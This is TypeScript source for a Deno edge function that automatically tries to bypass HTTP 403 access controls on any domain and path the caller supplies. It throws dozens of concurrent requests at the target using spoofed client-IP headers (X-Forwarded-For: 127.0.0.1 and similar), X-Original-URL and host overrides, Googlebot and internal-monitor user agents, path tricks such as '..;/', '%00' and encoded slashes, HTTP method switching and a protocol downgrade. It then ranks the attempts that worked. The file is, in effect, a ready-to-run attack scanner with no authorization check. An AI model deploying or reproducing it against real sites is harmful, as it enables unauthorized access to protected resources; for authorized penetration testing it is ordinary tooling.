import { serve } from "https://deno.land/std@0.168.0/http/server.ts";

const corsHeaders = {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Headers': 'authorization, x-client-info, apikey, content-type, x-supabase-client-platform, x-supabase-client-platform-version, x-supabase-client-runtime, x-supabase-client-runtime-version',
};

interface BypassResult {
    technique: string;
    category: string;
    url: string;
    statusCode: number;
    contentLength: number;
    success: boolean;
    evidence: string;
    headers?: Record<string, string>;
    responseTime: number;
}

// ──────────────────────────────────────────
// FAST FETCH — 6s timeout per request
// ──────────────────────────────────────────
async function quickFetch(
    url: string,
    method: string = 'GET',
    headers: Record<string, string> = {},
    timeout: number = 6000
): Promise<{ status: number; length: number; time: number } | null> {
    try {
        const controller = new AbortController();
        const timeoutId = setTimeout(() => controller.abort(), timeout);
        const start = Date.now();

        const resp = await fetch(url, {
            method,
            redirect: 'follow',
            signal: controller.signal,
            headers: { 'Accept': '*/*', ...headers },
        });
        clearTimeout(timeoutId);

        const body = await resp.text();
        return { status: resp.status, length: body.length, time: Date.now() - start };
    } catch {
        return null;
    }
}

// ──────────────────────────────────────────
// PARALLEL BATCH RUNNER
// ──────────────────────────────────────────
interface TestCase {
    technique: string;
    category: string;
    url: string;
    method: string;
    headers: Record<string, string>;
}

async function runBatch(
    tests: TestCase[],
    origStatus: number,
    concurrency: number = 10
): Promise<BypassResult[]> {
    const results: BypassResult[] = [];

    // Process in chunks of `concurrency`
    for (let i = 0; i < tests.length; i += concurrency) {
        const batch = tests.slice(i, i + concurrency);
        const batchResults = await Promise.allSettled(
            batch.map(async (test) => {
                const res = await quickFetch(test.url, test.method, test.headers);
                if (res && res.status !== origStatus && res.status < 500) {
                    return {
                        technique: test.technique,
                        category: test.category,
                        url: test.url,
                        statusCode: res.status,
                        contentLength: res.length,
                        success: res.status === 200 || res.status === 301 || res.status === 302,
                        evidence: `Status changed: ${origStatus} → ${res.status} (${res.length} bytes, ${res.time}ms)`,
                        headers: Object.keys(test.headers).length > 1 ? test.headers : undefined,
                        responseTime: res.time,
                    } as BypassResult;
                }
                return null;
            })
        );

        for (const r of batchResults) {
            if (r.status === 'fulfilled' && r.value) {
                results.push(r.value);
            }
        }
    }

    return results;
}

serve(async (req) => {
    if (req.method === 'OPTIONS') {
        return new Response(null, { headers: corsHeaders });
    }

    try {
        const { domain, targetPath, originalStatus } = await req.json();

        if (!domain || !targetPath) {
            return new Response(
                JSON.stringify({ error: 'Domain and targetPath are required' }),
                { status: 400, headers: { ...corsHeaders, 'Content-Type': 'application/json' } }
            );
        }

        const cleanDomain = domain.replace(/^https?:\/\//, '').replace(/\/+$/, '');
        const cleanPath = targetPath.startsWith('/') ? targetPath : `/${targetPath}`;
        const origStatus = originalStatus || 403;
        const baseUrl = `https://${cleanDomain}`;

        console.log(`[403 Bypass] Testing ${cleanPath} on ${cleanDomain} (original: ${origStatus})`);

        const allTests: TestCase[] = [];
        const defaultUA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36';

        // ── 1. HEADER INJECTION — most effective bypasses ──
        const ipPayloads = ['127.0.0.1', '0.0.0.0', 'localhost', '10.0.0.1', '::1', '0x7f.0x0.0x0.0x1'];
        const headerNames = [
            'X-Forwarded-For', 'X-Real-IP', 'X-Client-IP', 'X-Remote-IP', 'X-Remote-Addr',
            'True-Client-IP', 'Cluster-Client-IP', 'X-ProxyUser-Ip', 'X-Custom-IP-Authorization',
        ];

        for (const ip of ipPayloads) {
            for (const hdr of headerNames) {
                allTests.push({
                    technique: `${hdr}: ${ip}`,
                    category: 'IP Spoofing',
                    url: `${baseUrl}${cleanPath}`,
                    method: 'GET',
                    headers: { [hdr]: ip, 'User-Agent': defaultUA },
                });
            }
        }

        // URL Override
        allTests.push(
            { technique: 'X-Original-URL', category: 'URL Override', url: `${baseUrl}/`, method: 'GET', headers: { 'X-Original-URL': cleanPath, 'User-Agent': defaultUA } },
            { technique: 'X-Rewrite-URL', category: 'URL Override', url: `${baseUrl}/`, method: 'GET', headers: { 'X-Rewrite-URL': cleanPath, 'User-Agent': defaultUA } },
            { technique: 'X-Override-URL', category: 'URL Override', url: `${baseUrl}/`, method: 'GET', headers: { 'X-Override-URL': cleanPath, 'User-Agent': defaultUA } },
        );

        // Host Override
        allTests.push(
            { technique: 'X-Forwarded-Host: localhost', category: 'Host Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-Host': 'localhost', 'User-Agent': defaultUA } },
            { technique: 'X-Host: localhost', category: 'Host Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Host': 'localhost', 'User-Agent': defaultUA } },
        );

        // Referer
        allTests.push(
            { technique: 'Referer: same-origin', category: 'Referer Spoofing', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Referer': `${baseUrl}/`, 'User-Agent': defaultUA } },
            { technique: 'Referer: google.com', category: 'Referer Spoofing', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Referer': 'https://www.google.com/', 'User-Agent': defaultUA } },
        );

        // ── 2. PATH MANIPULATION ──
        const pathClean = cleanPath.replace(/\/+$/, '');
        const pathVariants = [
            `${pathClean}/`, `${pathClean}/.`, `${pathClean}/..;/`, `${pathClean}..;/`,
            `${pathClean};/`, `${pathClean}/;/`, `${pathClean}%20`, `${pathClean}%09`,
            `${pathClean}%00`, `${pathClean}?`, `${pathClean}//`, `${pathClean}/.//`,
            `${pathClean}/*`, `${pathClean}?anything=1`, `${pathClean}?debug=true`,
            pathClean.replace(/\//g, '%2f'),
            pathClean.replace(/\//g, '%252f'),
            `/..${pathClean}`, `/../..${pathClean}`, `/.${pathClean}`,
            `/anything/..${pathClean}`, `${pathClean}/../${pathClean.split('/').pop()}`,
            `${pathClean}.html`, `${pathClean}.php`, `${pathClean}.json`,
            `${pathClean}/index.html`, `${pathClean}/index.php`,
        ];

        // Case variants
        if (pathClean.length > 1) {
            const parts = pathClean.slice(1).split('/');
            pathVariants.push(
                '/' + parts.map(p => p.charAt(0).toUpperCase() + p.slice(1)).join('/'),
                '/' + parts.map(p => p.toUpperCase()).join('/'),
            );
        }

        for (const variant of [...new Set(pathVariants)]) {
            allTests.push({
                technique: `Path: ${variant}`,
                category: 'Path Manipulation',
                url: `${baseUrl}${variant}`,
                method: 'GET',
                headers: { 'User-Agent': defaultUA },
            });
        }

        // ── 3. HTTP METHOD SWITCHING ──
        for (const method of ['POST', 'PUT', 'PATCH', 'DELETE', 'HEAD', 'OPTIONS', 'TRACE']) {
            allTests.push({
                technique: `Method: ${method}`,
                category: 'HTTP Method',
                url: `${baseUrl}${cleanPath}`,
                method,
                headers: { 'User-Agent': defaultUA },
            });
        }

        // ── 4. USER-AGENT SPOOFING ──
        const uaList = [
            { name: 'Googlebot', ua: 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' },
            { name: 'Bingbot', ua: 'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)' },
            { name: 'Curl', ua: 'curl/7.68.0' },
            { name: 'Empty UA', ua: '' },
            { name: 'Internal Monitor', ua: 'Internal Service Monitor/1.0' },
            { name: 'Mobile Safari', ua: 'Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15' },
        ];

        for (const ua of uaList) {
            allTests.push({
                technique: `UA: ${ua.name}`,
                category: 'User-Agent',
                url: `${baseUrl}${cleanPath}`,
                method: 'GET',
                headers: { 'User-Agent': ua.ua },
            });
        }

        // ── 5. PROTOCOL DOWNGRADE ──
        allTests.push({
            technique: 'HTTP Downgrade',
            category: 'Protocol Downgrade',
            url: `http://${cleanDomain}${cleanPath}`,
            method: 'GET',
            headers: { 'User-Agent': defaultUA },
        });

        console.log(`[403 Bypass] Running ${allTests.length} tests with concurrency 10`);

        // Run ALL tests in parallel batches of 10
        const results = await runBatch(allTests, origStatus, 10);

        // Sort: successes first, then by status code
        results.sort((a, b) => {
            if (a.success !== b.success) return a.success ? -1 : 1;
            return a.statusCode - b.statusCode;
        });

        const successCount = results.filter(r => r.success).length;
        const partialCount = results.filter(r => !r.success).length;

        console.log(`[403 Bypass] Done: ${successCount} bypass(es), ${partialCount} partial, ${allTests.length} tested`);

        return new Response(
            JSON.stringify({
                results,
                stats: {
                    totalTested: allTests.length,
                    successCount,
                    partialCount,
                    originalStatus: origStatus,
                    targetPath: cleanPath,
                    categories: {
                        headerInjection: ipPayloads.length * headerNames.length + 5,
                        pathManipulation: pathVariants.length,
                        httpMethods: 7,
                        userAgents: uaList.length,
                        protocolDowngrade: 1,
                    },
                },
            }),
            { headers: { ...corsHeaders, 'Content-Type': 'application/json' } }
        );

    } catch (error) {
        console.error('[403 Bypass] Error:', error);
        return new Response(
            JSON.stringify({ error: error instanceof Error ? error.message : 'Bypass scan failed', detail: String(error) }),
            { status: 500, headers: { ...corsHeaders, 'Content-Type': 'application/json' } }
        );
    }
});
